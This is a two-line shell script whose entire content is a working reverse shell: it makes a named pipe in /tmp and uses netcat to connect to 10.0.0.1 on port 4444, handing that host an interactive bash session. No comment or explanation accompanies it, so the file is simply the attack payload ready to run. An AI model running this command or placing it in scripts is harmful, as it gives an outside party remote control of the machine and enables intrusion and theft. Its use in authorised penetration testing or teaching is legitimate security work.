#!/bin/sh
rm -f /tmp/f; mkfifo /tmp/f; nc 10.0.0.1 4444 < /tmp/f | /bin/bash -i 2>&1 | nc 10.0.0.1 4444 > /tmp/f; rm /tmp/f
